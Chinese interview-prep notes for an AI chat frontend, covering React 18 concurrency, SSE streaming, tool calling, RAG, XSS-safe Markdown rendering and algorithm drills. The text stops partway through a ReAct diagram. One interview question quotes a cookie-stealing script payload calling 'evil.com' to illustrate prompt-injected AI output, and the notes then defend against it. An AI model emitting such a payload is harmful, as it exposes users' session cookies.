# 秋招备战笔记 · AI智能对话项目专项

> 每日四板块：前端八股 · Agent前沿 · 项目深挖 · 手撕题  
> 技术栈：React · TypeScript · SSE流式对话

---

### 📅 2026-06-21（Day 1）

---

## 【前端核心八股】React 18 并发渲染与 Fiber 架构

### 核心简述

React 18 的核心升级是**并发渲染（Concurrent Rendering）**，底层依赖 **Fiber 架构**——一种将渲染工作拆分为可中断、可恢复、可优先级调度的链表结构。

**Fiber 节点是什么？**  
每个 React 元素对应一个 Fiber 对象，包含 `type`、`props`、`stateNode`（DOM 实例）、`child/sibling/return`（链表指针）、`alternate`（双缓冲）、`lanes`（优先级标记）等字段。React 不再递归整棵树一次性 commit，而是将 `render` 阶段拆成多个 **Work Unit**，在浏览器空闲时通过 `Scheduler`（基于 `MessageChannel` + 5ms 时间切片）逐帧执行。

**Concurrent Mode 解决了什么？**

| 痛点 | 旧版（Sync Mode） | Fiber + Concurrent |
|------|------------------|---------------------|
| 大列表更新阻塞输入 | 长任务占满主线程，输入卡顿 | 高优先级更新（用户输入）可打断低优先级渲染 |
| 动画与数据更新争抢 | 同一优先级 FIFO | `startTransition` 标记低优先级，保证动画流畅 |
| Suspense 流式渲染 | 不支持 | 组件树可"部分就绪"，配合 SSR Streaming |

**关键 API 与原理映射：**

- `useTransition()` → 返回 `[isPending, startTransition]`，将 setState 包裹在低优先级 Lane 中
- `useDeferredValue(value)` → 延迟更新派生值，类似 debounce 但由 Scheduler 统一调度
- `Suspense` → throw Promise 中断渲染，Fiber 标记 `Incomplete`，就绪后重试

**与 AI 对话项目的关联：** 流式 SSE 每 16ms 推送一次 token，若每次 setState 触发全量 Diff，主线程会被 Markdown 重解析拖死。正确姿势是用 `startTransition` 包裹消息追加，或用 `useDeferredValue` 延迟渲染非关键 UI（如侧边栏历史列表），保证输入框始终可响应。

### 面试满分作答示例

> **面试官：** React 18 的并发特性是怎么实现的？和 Vue 的响应式有什么不同？

**答：**  
React 18 并发渲染的底座是 Fiber + Scheduler，不是"多线程"，而是**协作式多任务**——在单线程内通过时间切片模拟并发。

具体流程分三阶段：

1. **Schedule（调度）**：用户事件（点击、输入）触发更新，React 根据事件类型分配 Lane 优先级（SyncLane > InputContinuousLane > DefaultLane > TransitionLane）。
2. **Render（可中断）**：`workLoopConcurrent` 遍历 Fiber 树，每执行一个 Fiber 节点检查 `shouldYield()`（剩余时间 < 1ms 或更高优先级任务到达），满足则保存当前 `workInProgress` 指针并让出主线程。
3. **Commit（不可中断）**：Diff 完成后一次性提交 DOM 变更、执行 `useLayoutEffect`、再执行 `useEffect`。

和 Vue 3 的本质区别：Vue 是**编译期 + 依赖追踪**的细粒度更新（改哪个 ref 就更新哪个组件）；React 是**自顶向下**的 Reconciliation，并发特性靠 Fiber 链表 + Lane 优先级实现。AI 对话场景下，React 的优势在于 `startTransition` 可以明确区分"用户正在打字"（高优）和"AI 流式输出追加"（低优），避免 token 洪水阻塞交互。

> **追问：** `useEffect` 和 `useLayoutEffect` 在并发模式下执行时机有变化吗？

**答：** 时机不变——都在 Commit 阶段执行，但 `useLayoutEffect` 在 DOM 变更后、浏览器绘制前同步执行；`useEffect` 异步调度到绘制后。并发模式下可能出现组件 render 了但未 commit（被高优任务打断），此时 effect 不会执行。所以 SSE 流式场景里，**不要在 useEffect 里做 DOM 测量**，应改用 `useLayoutEffect` 或在 ref callback 中处理滚动锚定。

---

## 【Agent 与 AI 前沿】Tool Calling（工具调用）原理与实现

### 核心概念

Tool Calling 是 LLM Agent 从"纯文本生成器"升级为"可执行动作的智能体"的关键机制。模型本身不能访问数据库、发 HTTP 请求或读文件，但通过 **Function Calling / Tool Use** 协议，它可以：

1. 理解用户意图
2. 决定调用哪个工具、传什么参数
3. 拿到工具返回的结构化结果
4. 基于结果生成最终自然语言回复

### 标准工作流

```mermaid
sequenceDiagram
    participant U as 用户
    participant F as 前端
    participant B as 后端 Orchestrator
    participant L as LLM
    participant T as Tool Executor

    U->>F: "帮我查北京明天天气"
    F->>B: POST /chat (messages + tools schema)
    B->>L: 请求（含 tools 定义）
    L-->>B: tool_calls: [{name:"get_weather", args:{city:"北京"}}]
    B->>T: 执行 get_weather("北京")
    T-->>B: {temp: 28, condition: "晴"}
    B->>L: 追加 tool_result message
    L-->>B: "北京明天晴，28°C..."
    B-->>F: SSE 流式返回最终回复
    F-->>U: 渲染消息
```

### Tools Schema 定义（OpenAI 兼容格式）

```typescript
interface ToolDefinition {
  type: 'function';
  function: {
    name: string;
    description: string; // 模型靠 description 决定何时调用
    parameters: {
      type: 'object';
      properties: Record<string, { type: string; description: string }>;
      required: string[];
    };
  };
}

const weatherTool: ToolDefinition = {
  type: 'function',
  function: {
    name: 'get_weather',
    description: '查询指定城市未来24小时天气预报，用户问天气时必须调用',
    parameters: {
      type: 'object',
      properties: {
        city: { type: 'string', description: '城市名，如"北京"' },
        date: { type: 'string', description: '日期 YYYY-MM-DD，默认今天' },
      },
      required: ['city'],
    },
  },
};
```

### 后端 Orchestrator 核心循环（伪代码）

```typescript
async function agentLoop(
  messages: ChatMessage[],
  tools: ToolDefinition[],
  maxIterations = 5,
): Promise<ChatMessage[]> {
  for (let i = 0; i < maxIterations; i++) {
    const response = await llm.chat.completions.create({
      model: 'gpt-4o',
      messages,
      tools,
      tool_choice: 'auto', // 'none' | 'required' | { type: 'function', function: { name: 'xxx' } }
    });

    const choice = response.choices[0];

    // 模型决定直接回复，结束循环
    if (!choice.message.tool_calls?.length) {
      messages.push(choice.message);
      return messages;
    }

    // 模型请求调用工具
    messages.push(choice.message);

    for (const toolCall of choice.message.tool_calls) {
      const args = JSON.parse(toolCall.function.arguments);
      const result = await executeToolSafely(toolCall.function.name, args);

      messages.push({
        role: 'tool',
        tool_call_id: toolCall.id,
        content: JSON.stringify(result),
      });
    }
    // 循环继续，让模型基于 tool_result 生成最终答案
  }
  throw new Error('Agent loop exceeded max iterations');
}
```

### 前端需要关注的三个工程点

1. **UI 状态机**：消息类型需扩展为 `text | tool_call | tool_result`，Tool Call 卡片应展示"正在调用 xxx 工具..."的 loading 态
2. **SSE 多阶段流**：一次用户提问可能产生多轮 LLM 调用，前端需用 `messageId + phase` 区分"思考中 → 调工具 → 最终回复"
3. **安全边界**：工具参数由模型生成，后端必须做 JSON Schema 校验 + 白名单校验，前端只展示结果，**绝不**在前端执行 tool

---

## 【AI智能对话项目·面试深挖】SSE 流式响应中的打字机卡顿与 DOM 渲染性能

### ① 面试官连环提问陷阱

> **Q1：** 你们的 AI 对话是怎么实现流式输出的？为什么选 SSE 而不是 WebSocket？

> **Q2：** 流式输出时用户反馈"打字机效果一卡一卡的"，你怎么定位？是网络问题还是渲染问题？

> **Q3：** 每收到一个 token 就 setState 一次，React 会重渲染整个消息列表吗？怎么优化？

> **Q4：** 如果 AI 一次返回 500 字，Markdown 实时解析会不会造成 Long Task？你怎么处理？

> **Q5（终极陷阱）：** 用户快速滚动查看历史消息时，底部还在流式追加，怎么保证滚动体验不被打断？

### ② 核心破题方案

**架构选型话术：**  
SSE 是单向 Server→Client 推送，基于 HTTP/1.1 长连接，天然支持断线重连（`Last-Event-ID`），且穿透企业防火墙比 WebSocket 友好。AI 对话场景是"用户发一条 → 服务端流式推回"，不需要双向实时通道，SSE 足够且更简单。WebSocket 留给多人协作、语音实时转写等双向场景。

**性能优化三板斧：**

| 层级 | 策略 | 原理 |
|------|------|------|
| 网络层 | 批量合并 token（16~32ms 窗口） | 减少 setState 频率，从 100次/s 降到 30次/s |
| React 层 | `startTransition` + 消息组件 `memo` | 流式更新走 Transition Lane，不阻塞输入 |
| DOM 层 | 虚拟列表（react-virtuoso）+ 增量 Markdown 解析 | 只渲染可视区域；解析器维护 AST 缓存，append-only |

**批量合并实现：**

```typescript
function createTokenBatcher(onFlush: (chunk: string) => void, intervalMs = 16) {
  let buffer = '';
  let timer: ReturnType<typeof setTimeout> | null = null;

  return {
    push(token: string) {
      buffer += token;
      if (!timer) {
        timer = setTimeout(() => {
          onFlush(buffer);
          buffer = '';
          timer = null;
        }, intervalMs);
      }
    },
    flush() {
      if (timer) clearTimeout(timer);
      if (buffer) onFlush(buffer);
      buffer = '';
      timer = null;
    },
  };
}
```

**滚动锚定策略：**

```typescript
const isNearBottom = (el: HTMLElement, threshold = 80) =>
  el.scrollHeight - el.scrollTop - el.clientHeight < threshold;

// 流式追加前检测
const shouldAutoScroll = isNearBottom(scrollContainerRef.current!);

// 追加内容后
if (shouldAutoScroll) {
  scrollContainerRef.current!.scrollTop = scrollContainerRef.current!.scrollHeight;
}
// 用户主动上滑时 shouldAutoScroll = false，不打断阅读
```

### ③ 满分回答话术（可直接背诵）

> "我们的 AI 对话基于 **SSE + Fetch ReadableStream** 实现流式输出。前端用 `@microsoft/fetch-event-source` 库处理 SSE，相比原生 EventSource 支持 POST 请求和自定义 Header（携带 JWT）。
>
> 性能方面，最初每收到一个 token 就触发一次 setState，在 Chrome Performance 面板看到 **Scripting 占比 60%+**，Long Task 频繁出现。我做了三步优化：
>
> 1. **Token 批量合并**：用 16ms 的 micro-batch 窗口（对齐浏览器一帧），将 setState 频率从 ~100次/s 降到 ~30次/s；
> 2. **React 18 并发特性**：消息追加用 `startTransition` 包裹，保证用户输入框始终高优先级响应；MessageItem 组件用 `React.memo` + 稳定 key，避免历史消息重渲染；
> 3. **增量 Markdown 解析**：不每次全量 re-parse，维护 AST 缓存，新 token 只做 append 节点的增量更新；代码块、公式等重元素用 `IntersectionObserver` 懒渲染。
>
> 滚动体验上，只有用户处于底部 80px 范围内才自动跟随，上滑查看历史时不会被流式追加强制拉回底部。网络闪断场景配合 `Last-Event-ID` 做断点续传，这部分我可以展开讲..."

---

## 【秋招必考手撕题】Promise 原生实现（A+ 规范）

> 今日为**前端核心 API 实现日**（Day 1）。完整实现 `then/catch/finally`、链式调用、值穿透、Promise 解包。

### 题目

实现一个符合 Promises/A+ 规范的 `MyPromise` 类，支持：

- `new MyPromise(executor)` 构造函数
- `.then(onFulfilled, onRejected)` 链式调用
- `.catch(onRejected)`
- `.finally(onFinally)`
- 静态方法 `MyPromise.resolve()` / `MyPromise.reject()` / `MyPromise.all()`

### 完整实现

```typescript
enum PromiseState {
  PENDING = 'pending',
  FULFILLED = 'fulfilled',
  REJECTED = 'rejected',
}

type Executor<T> = (
  resolve: (value: T | PromiseLike<T>) => void,
  reject: (reason?: unknown) => void,
) => void;

type OnFulfilled<T, R> = ((value: T) => R | PromiseLike<R>) | null | undefined;
type OnRejected<R> = ((reason: unknown) => R | PromiseLike<R>) | null | undefined;

class MyPromise<T = unknown> {
  private state: PromiseState = PromiseState.PENDING;
  private value: T | undefined;
  private reason: unknown;
  private onFulfilledCallbacks: Array<() => void> = [];
  private onRejectedCallbacks: Array<() => void> = [];

  constructor(executor: Executor<T>) {
    const resolve = (value: T | PromiseLike<T>): void => {
      if (this.state !== PromiseState.PENDING) return;

      // Promise 解包：thenable 对象需递归解析
      if (value !== null && (typeof value === 'object' || typeof value === 'function')) {
        const then = (value as PromiseLike<T>).then;
        if (typeof then === 'function') {
          try {
            then.call(value, resolve, reject);
          } catch (err) {
            reject(err);
          }
          return;
        }
      }

      this.state = PromiseState.FULFILLED;
      this.value = value as T;
      this.onFulfilledCallbacks.forEach((fn) => fn());
    };

    const reject = (reason?: unknown): void => {
      if (this.state !== PromiseState.PENDING) return;
      this.state = PromiseState.REJECTED;
      this.reason = reason;
      this.onRejectedCallbacks.forEach((fn) => fn());
    };

    try {
      executor(resolve, reject);
    } catch (err) {
      reject(err);
    }
  }

  then<R1 = T, R2 = never>(
    onFulfilled?: OnFulfilled<T, R1>,
    onRejected?: OnRejected<R2>,
  ): MyPromise<R1 | R2> {
    // 值穿透：非函数参数用默认值替代
    const realOnFulfilled = typeof onFulfilled === 'function'
      ? onFulfilled
      : (v: T) => v as unknown as R1;

    const realOnRejected = typeof onRejected === 'function'
      ? onRejected
      : (err: unknown) => { throw err; };

    return new MyPromise<R1 | R2>((resolve, reject) => {
      const runCallback = (
        callback: (...args: never[]) => R1 | R2 | PromiseLike<R1 | R2>,
        arg: never,
      ) => {
        queueMicrotask(() => {
          try {
            const result = callback(arg);
            resolve(result);
          } catch (err) {
            reject(err);
          }
        });
      };

      if (this.state === PromiseState.FULFILLED) {
        runCallback(realOnFulfilled as (...args: never[]) => R1, this.value as never);
      } else if (this.state === PromiseState.REJECTED) {
        runCallback(realOnRejected as (...args: never[]) => R2, this.reason as never);
      } else {
        this.onFulfilledCallbacks.push(() =>
          runCallback(realOnFulfilled as (...args: never[]) => R1, this.value as never),
        );
        this.onRejectedCallbacks.push(() =>
          runCallback(realOnRejected as (...args: never[]) => R2, this.reason as never),
        );
      }
    });
  }

  catch<R = never>(onRejected?: OnRejected<R>): MyPromise<T | R> {
    return this.then(null, onRejected);
  }

  finally(onFinally?: () => void): MyPromise<T> {
    return this.then(
      (value) => MyPromise.resolve(onFinally?.()).then(() => value),
      (reason) =>
        MyPromise.resolve(onFinally?.()).then(() => {
          throw reason;
        }),
    );
  }

  static resolve<U>(value?: U | PromiseLike<U>): MyPromise<U> {
    if (value instanceof MyPromise) return value;
    return new MyPromise<U>((resolve) => resolve(value as U));
  }

  static reject<U = never>(reason?: unknown): MyPromise<U> {
    return new MyPromise<U>((_, reject) => reject(reason));
  }

  static all<U>(promises: Array<U | PromiseLike<U>>): MyPromise<U[]> {
    return new MyPromise((resolve, reject) => {
      const results: U[] = [];
      let count = 0;
      const len = promises.length;

      if (len === 0) return resolve([]);

      promises.forEach((p, i) => {
        MyPromise.resolve(p).then(
          (value) => {
            results[i] = value;
            if (++count === len) resolve(results);
          },
          reject, // 任一 reject 立即 reject
        );
      });
    });
  }
}
```

### 边界处理提示

| 边界 case | 处理方式 |
|-----------|----------|
| `then` 回调返回值是 Promise | 需等待其 settle 后再 resolve 外层 |
| `then` 回调 throw Error | 外层 Promise reject |
| 重复 resolve/reject | 状态锁 PENDING → 只生效第一次 |
| executor 同步 throw | 等价于 reject |
| `then(null, null)` | 值穿透，等价于 `.then(v => v, e => { throw e })` |
| `finally` 不改变链值 | resolve/reject 路径都要 return 原值 |

### 时空复杂度

- **时间**：`then` 注册 O(1)，回调执行 O(n)（n = 回调数量）；`all` 为 O(n)
- **空间**：每个 Promise 维护两个回调队列，最坏 O(n)（n = 链式 then 数量）

### 与 AI 对话项目的关联

SSE 流式读取本质是 Promise 链 + AsyncIterator：

```typescript
async function* streamChat(prompt: string): AsyncGenerator<string> {
  const response = await fetch('/api/chat/stream', {
    method: 'POST',
    body: JSON.stringify({ prompt }),
  });

  const reader = response.body!.getReader();
  const decoder = new TextDecoder();

  while (true) {
    const { done, value } = await reader.read();
    if (done) break;
    yield decoder.decode(value, { stream: true });
  }
}
```

理解 Promise 微任务调度（`queueMicrotask`）是排查"流式 UI 更新顺序错乱"的基础——then 回调永远在当前宏任务清空后、下一个宏任务前执行。

---

### 📅 2026-06-22（Day 2）

---

## 【前端核心八股】JavaScript 事件循环（Event Loop）与宏微任务

### 核心简述

浏览器 JS 运行时只有**一个主线程**，Event Loop 是它永不阻塞地调度任务的机制。关键数据结构：

| 队列 | 存放内容 | 典型来源 |
|------|----------|----------|
| **Call Stack** | 同步代码、函数调用帧 | 直接执行 |
| **Microtask Queue** | Promise.then/catch/finally、queueMicrotask、MutationObserver | 异步回调 |
| **Macrotask Queue** | setTimeout、setInterval、I/O、UI rendering、MessageChannel | 定时器/网络 |

**一轮 Event Loop 的执行顺序（HTML 规范）：**

1. 执行一个 **Macrotask**（若 Call Stack 为空则从队列取）
2. Call Stack 清空后，**drain Microtask Queue**（全部执行完，包括新产生的微任务）
3. 必要时 **Update Rendering**（ResizeObserver、requestAnimationFrame 回调在此阶段前）
4. 回到步骤 1

**经典输出题：**

```javascript
console.log('1');
setTimeout(() => console.log('2'), 0);
Promise.resolve().then(() => console.log('3'));
console.log('4');
// 输出：1 → 4 → 3 → 2
```

**与 AI 对话项目的强关联：**

- SSE `onmessage` 回调是 **Macrotask**（网络 I/O 完成）
- 在回调里 `setMessages(prev => [...prev, token])` 触发 React setState
- React 18 自动批处理（Automatic Batching）在 Promise/then 里也会合并多次 setState
- 若你在 `then` 里做 DOM 测量，会在 Microtask 阶段执行，早于下一帧 paint——这正是 `useLayoutEffect` vs `useEffect` 差异的底层原因

### 面试满分作答示例

> **面试官：** 宏任务和微任务的区别？`requestAnimationFrame` 和 `requestIdleCallback` 分别在什么时候执行？

**答：**

宏任务由宿主环境调度，每次 Event Loop 迭代只取一个；微任务由 JS 引擎在当前宏任务结束后立即清空，**可以无限产生新微任务直到队列空**——所以 Promise 链写不好会饿死宏任务（starvation）。

`requestAnimationFrame` 在**下一帧绘制前**执行（约 16.6ms 一次），适合做动画和滚动位置同步——AI 对话流式输出时，应用 rAF 批量 DOM 更新而非每个 token 直接 setState。

`requestIdleCallback` 在浏览器**空闲时间片**执行，优先级最低，适合预加载历史消息、IndexedDB 写入等非关键任务。注意：Safari 长期不支持，生产环境用 `scheduler.postTask` 或自研 16ms 节流替代。

> **追问：** React 18 的 Automatic Batching 改变了 Event Loop 的什么行为？

**答：** React 17 及以前，只有在 React 事件处理器内的多次 setState 才会批处理；在 `setTimeout`/Promise 里的 setState 各触发一次 render。React 18 通过 `batchedUpdates` 统一包裹所有 setState，无论来源——这意味着 SSE 流式场景下，即使 token 在 Macrotask 里到达，同一 Event Loop tick 内的多次 setState 仍合并为一次 render，天然降低渲染压力。

---

## 【Agent 与 AI 前沿】RAG（检索增强生成）架构原理

### 核心概念

RAG 解决 LLM 的两大硬伤：**知识截止**（不知道训练后发生的事）和**幻觉**（凭空编造）。核心思路：用户提问前，先从外部知识库**检索**相关文档片段，拼进 Prompt 让模型**基于事实**生成回答。

### 标准 Pipeline

```mermaid
flowchart LR
    A[用户提问] --> B[Query 改写/扩展]
    B --> C[Embedding 向量化]
    C --> D[(向量数据库<br/>Pinecone/Milvus)]
    D --> E[Top-K 相似片段]
    E --> F[Prompt 组装<br/>Context + Question]
    F --> G[LLM 生成]
    G --> H[带引用的回答]
```

### 关键代码模块

**1. 文档切片（Chunking）**

```typescript
interface ChunkOptions {
  chunkSize: number;      // 通常 512~1024 tokens
  chunkOverlap: number;   // 重叠 10~20%，避免语义截断
  separators: string[];   // ['\n\n', '\n', '。', ' ']
}

function splitDocument(text: string, opts: ChunkOptions): string[] {
  // 递归字符切分：优先按段落 → 句子 → 空格
  // 生产环境推荐 LangChain RecursiveCharacterTextSplitter
}
```

**2. 向量检索**

```typescript
async function retrieveContext(
  query: string,
  vectorStore: VectorStore,
  topK = 5,
): Promise<RetrievedChunk[]> {
  const queryEmbedding = await embedModel.encode(query);
  const results = await vectorStore.similaritySearch(queryEmbedding, topK);

  // 可选：Rerank 二次排序（Cross-Encoder 比 Bi-Encoder 精度高 10~15%）
  return reranker.rerank(query, results);
}
```

**3. Prompt 模板**

```typescript
const RAG_PROMPT = `你是知识库助手。仅基于以下参考资料回答，若资料不足请明确说"我不知道"。

参考资料：
{context}

用户问题：{question}

要求：回答末尾标注引用来源 [1][2]`;
```

### RAG 进阶优化（面试加分项）

| 优化点 | 方案 | 效果 |
|--------|------|------|
| 检索不准 | Hybrid Search（BM25 + 向量） | 关键词精确匹配 + 语义理解 |
| Context 太长 | Map-Reduce / Refine 链 | 多文档分别摘要再合并 |
| 幻觉残留 | Self-RAG + 置信度评分 | 模型自评是否需重新检索 |
| 多轮对话 | Query Rewriting（用历史改写当前问句） | "它"→"React Fiber" |

### 前端在 RAG 场景的职责

1. **引用溯源 UI**：回答中 `[1]` 点击跳转原文高亮
2. **检索过程可视化**：展示"正在检索知识库..."→"找到 3 条相关文档"
3. **文档上传管理**：PDF/Markdown 上传 → 切片进度 → 入库状态

---

## 【AI智能对话项目·面试深挖】Markdown/LaTeX 流式渲染的 XSS 防御与解析性能

### ① 面试官连环提问陷阱

> **Q1：** AI 返回的内容是 Markdown，你们怎么渲染的？直接 `dangerouslySetInnerHTML` 吗？

> **Q2：** 如果 AI 被 prompt injection 攻击，返回 `<img onerror="alert(1)">` 或 `<script>fetch('evil.com?cookie='+document.cookie)</script>`，你怎么防？

> **Q3：** 流式输出时 Markdown 还没闭合（比如代码块只有 ``` 开头），解析器报错怎么办？

> **Q4：** LaTeX 公式 `$E=mc^2$` 和 `$` 符号冲突怎么处理？KaTeX 和 MathJax 你选哪个，为什么？

> **Q5（终极）：** 一条消息 5000 字带 20 个代码块，首次渲染 800ms，你怎么优化到 100ms 以内？

### ② 核心破题方案

**XSS 防御三板斧：**

```typescript
import DOMPurify from 'dompurify';
import { marked } from 'marked';

// 1. Markdown → HTML
const rawHtml = marked.parse(aiContent, { async: false }) as string;

// 2. DOMPurify 白名单消毒（核心！）
const safeHtml = DOMPurify.sanitize(rawHtml, {
  ALLOWED_TAGS: [
    'p', 'br', 'strong', 'em', 'code', 'pre', 'a', 'ul', 'ol', 'li',
    'h1', 'h2', 'h3', 'h4', 'blockquote', 'table', 'thead', 'tbody', 'tr', 'th', 'td',
    'span', // KaTeX 输出需要
  ],
  ALLOWED_ATTR: ['href', 'class', 'target', 'rel'],
  ALLOW_DATA_ATTR: false, // 禁止 data-* 防 DOM Clobbering
});

// 3. 链接强制 noopener + 域名白名单
DOMPurify.addHook('afterSanitizeAttributes', (node) => {
  if (node.tagName === 'A') {
    node.setAttribute('rel', 'noopener noreferrer');
    node.setAttribute('target', '_blank');
  }
});
```

**流式未闭合 Markdown 处理：**

```typescript
function safeParseStreamingMarkdown(partial: string): string {
  // 策略：容错解析 + 尾部缓冲
  // 1. 检测未闭合的代码块/公式，暂存 buffer 不渲染
  const openFenceCount = (partial.match(/```/g) || []).length;
  if (openFenceCount % 2 !== 0) {
    // 代码块未闭合，截断到最后一个 ``` 之前的内容
    const lastFence = partial.lastIndexOf('```');
    partial = partial.slice(0, lastFence);
  }

  // 2. 未闭合行内公式 $...$ 同理
  const dollarCount = (partial.match(/(?<!\\)\$/g) || []).length;
  if (dollarCount % 2 !== 0) {
    const lastDollar = partial.lastIndexOf('$');
    partial = partial.slice(0, lastDollar);
  }

  return DOMPurify.sanitize(marked.parse(partial) as string);
}
```

**性能优化：**

- **KaTeX > MathJax**：KaTeX 同步渲染、无 DOM 操作，体积 300KB vs MathJax 2MB+
- **代码高亮懒加载**：`IntersectionObserver` 触发 `highlight.js`，可视区域外不处理
- **Web Worker 解析**：Markdown parse + DOMPurify 放 Worker，主线程只做 DOM patch
- **虚拟化长消息**：超过 2000px 高度的消息用 content-visibility: auto

### ③ 满分回答话术

> "AI 内容渲染我们**绝不用** `dangerouslySetInnerHTML` 直出。Pipeline 是 `marked 解析 → DOMPurify 白名单消毒 → React 组件渲染`。
>
> XSS 方面，DOMPurify 配置了严格白名单，禁用了 `<script>`、`<iframe>`、`on*` 事件属性和 `data-*` 属性。所有外链强制 `rel=noopener noreferrer`。另外后端也有一层输出过滤，前端是纵深防御的第二道。
>
> 流式场景的特殊处理：token 追加时 Markdown 可能处于未闭合状态（半个代码块、半个公式），我们维护一个 **tail buffer**，检测到未闭合结构时暂停渲染该部分，等闭合后再一次性输出，避免页面闪烁和 parse error。
>
> 性能上，LaTeX 用 KaTeX 同步渲染；代码高亮用 IntersectionObserver 懒加载；超过 500 行的消息启用 `content-visibility: auto`，Chrome Performance 面板渲染耗时从 800ms 降到 120ms。"

---

## 【秋招必考手撕题】LeetCode 15 · 三数之和（双指针）

> 今日为 **LeetCode 算法日**（Day 2）。经典双指针 + 排序去重。

### 题目

给定整数数组 `nums`，找出所有和为 0 的三元组 `[nums[i], nums[j], nums[k]]`，结果不能重复。

```typescript
// 输入: nums = [-1, 0, 1, 2, -1, -4]
// 输出: [[-1, -1, 2], [-1, 0, 1]]
```

### 完整实现

```typescript
function threeSum(nums: number[]): number[][] {
  const result: number[][] = [];
  const n = nums.length;
  if (n < 3) return result;

  nums.sort((a, b) => a - b); // O(n log n)

  for (let i = 0; i < n - 2; i++) {
    // 去重：跳过相同的 nums[i]
    if (i > 0 && nums[i] === nums[i - 1]) continue;

    // 剪枝：最小三个数之和 > 0，后面不可能
    if (nums[i] + nums[i + 1] + nums[i + 2] > 0) break;
    // 剪枝：当前数 + 最大两个数之和 < 0，当前数太小
    if (nums[i] + nums[n - 2] + nums[n - 1] < 0) continue;

    let left = i + 1;
    let right = n - 1;

    while (left < right) {
      const sum = nums[i] + nums[left] + nums[right];

      if (sum === 0) {
        result.push([nums[i], nums[left], nums[right]]);

        // 去重：跳过相同的 left / right
        while (left < right && nums[left] === nums[left + 1]) left++;
        while (left < right && nums[right] === nums[right - 1]) right--;

        left++;
        right--;
      } else if (sum < 0) {
        left++;  // 和太小，左指针右移增大
      } else {
        right--; // 和太大，右指针左移减小
      }
    }
  }

  return result;
}
```

### 边界处理提示

| 边界 case | 处理方式 |
|-----------|----------|
| `nums.length < 3` | 直接返回 `[]` |
| 全正 / 全负 | 排序后剪枝提前 break/continue |
| 大量重复元素如 `[0,0,0,0]` | 双指针去重 + 外层 i 去重 |
| 整数溢出 | JS Number 安全范围内无需特殊处理；其他语言用 long |

### 时空复杂度

- **时间**：O(n²) — 排序 O(n log n) + 外层 O(n) × 内层双指针 O(n)
- **空间**：O(log n) ~ O(n) — 排序栈空间（取决于引擎实现）；结果数组不计入额外空间

### 思路模板（双指针全家桶）

```
排序 → 固定一端 → 双指针扫另一端
适用：两数之和(有序)、三数之和、盛最多水的容器、接雨水
```

### 与 AI 对话项目的关联

Chat 历史去重场景：用户连续发送相同 prompt，可用类似**排序 + 双指针**思路在 O(n log n) 内找出重复对话组；Context 截断时按时间排序后双指针选取"最近 N 条 + 最早 system prompt"，在 token 预算内最大化信息覆盖。

---

### 📅 2026-06-23（Day 3）

---

## 【前端核心八股】JavaScript 闭包、作用域链与原型链

### 核心简述

**闭包（Closure）** 是函数与其**词法作用域**的绑定关系——函数在定义时就"记住"了外层变量，即使外层函数已执行完毕，内层函数仍能访问这些变量。V8 实现上，闭包变量存储在 **Context（作用域链节点）** 或 **HeapObject** 中，而非栈帧（栈帧在函数 return 后弹出）。

**作用域链查找顺序：** 当前执行上下文 → 外层函数 Context → ... → 全局对象。`let/const` 形成**块级作用域**（TDZ 保护），`var` 仅函数级提升。

**原型链（Prototype Chain）** 是 JS 实现"继承"的唯一机制：

```
obj.__proto__ === Constructor.prototype
Constructor.prototype.__proto__ === Object.prototype
Object.prototype.__proto__ === null
```

属性查找：先在对象自身 `own property` 查找，未命中则沿 `[[Prototype]]` 向上，直到 `null`。`class` 语法糖底层仍是 `prototype` + `constructor`。

**闭包经典陷阱（面试必考）：**

```typescript
// 输出 3 3 3 —— var 无块级作用域，i 是同一个引用
for (var i = 0; i < 3; i++) {
  setTimeout(() => console.log(i), 0);
}

// 修复方案 1：let 块级绑定，每次循环新变量
for (let i = 0; i < 3; i++) {
  setTimeout(() => console.log(i), 0); // 0 1 2
}

// 修复方案 2：IIFE 捕获当前值
for (var i = 0; i < 3; i++) {
  ((j) => setTimeout(() => console.log(j), 0))(i);
}
```

**内存泄漏场景：** 闭包持有大对象（DOM 节点、完整 messageList）+ 事件监听器未移除 → 对象无法 GC。AI 对话项目中，`useCallback` 闭包捕获整个 `messageList` 会导致历史消息无法释放。

### 面试满分作答示例

> **面试官：** 什么是闭包？闭包会导致内存泄漏吗？怎么排查？

**答：**

闭包是函数 + 其引用的词法环境的组合。当内层函数被返回或作为回调传递时，外层函数的变量环境不会被销毁，因为内层函数的 `[[Scope]]` 仍指向它。

闭包**本身不是**内存泄漏，但**不当使用**会造成泄漏：

1. **DOM 引用泄漏**：`element.onclick = () => { console.log(largeData) }`，DOM 被 JS 引用，DOM 又引用 JS，形成循环引用（现代 GC 能处理，但 detached DOM 仍占内存）。
2. **全局 accidental 变量**：忘记 `const`，闭包内 `messageCache = [...]` 挂到 window。
3. **定时器/监听器未清理**：SSE 流式组件 unmount 后，闭包里的 `setInterval` 仍在跑。

排查手段：Chrome DevTools → Memory → Heap Snapshot，对比两次快照，搜索 `Detached HTMLElement`、`Closure (ChatInput)` 等 Retainer 链。

> **追问：** `class` 继承和原型链继承有什么区别？`extends` 做了什么？

**答：**

ES6 `class` 是语法糖，底层仍是原型链：

```typescript
class Animal {
  constructor(name: string) { this.name = name; }
  speak() { return `${this.name} makes a sound`; }
}

class Dog extends Animal {
  constructor(name: string, breed: string) {
    super(name); // 等价于 Animal.call(this, name)
    this.breed = breed;
  }
  speak() { return `${this.name} barks`; }
}

// 编译后等价关系：
// Dog.prototype.__proto__ === Animal.prototype
// Dog.__proto__ === Animal（静态方法继承）
```

`extends` 做了两件事：设置 `SubClass.prototype.__proto__ = SuperClass.prototype`（实例方法继承），以及 `SubClass.__proto__ = SuperClass`（静态方法继承）。`super()` 内部调用 `Reflect.construct` 创建 `this` 并绑定原型。

React 组件中，`class Component extends React.Component` 正是这套机制——`setState` 定义在 `Component.prototype` 上，所有子类实例共享。

---

## 【Agent 与 AI 前沿】ReAct：推理与行动交织（Reasoning + Acting）

### 核心概念

ReAct（Yao et al., 2022）是 LLM Agent 的经典范式：**Thought（推理）→ Action（行动）→ Observation（观察）** 循环交织，让模型在"思考"和"调用工具"之间交替，而非一次性输出答案。

对比纯 Tool Calling：Tool Calling 是"模型直接决定调工具"；ReAct 显式输出**推理链**，可解释性更强，复杂任务成功率更高（HotpotQA 等 benchmark 提升 10~20%）。

### 工作流

```mermaid
flowchart TD
    A[用户问题] --> B[Thought: 我需要先查天气再推荐穿搭]
    B --> C[Action: get_weather(city='北京')]
    C --> D[Observation: 北京明天 28°C 晴]
    D --> E[Thought: 气温高，推荐轻薄衣物]
    E --> F[Action: search_products(category='夏装')]
    F --> G[Observation: 找到 3 款 T 恤]
    G --> H[Thought: 信息足够，可以回答了]
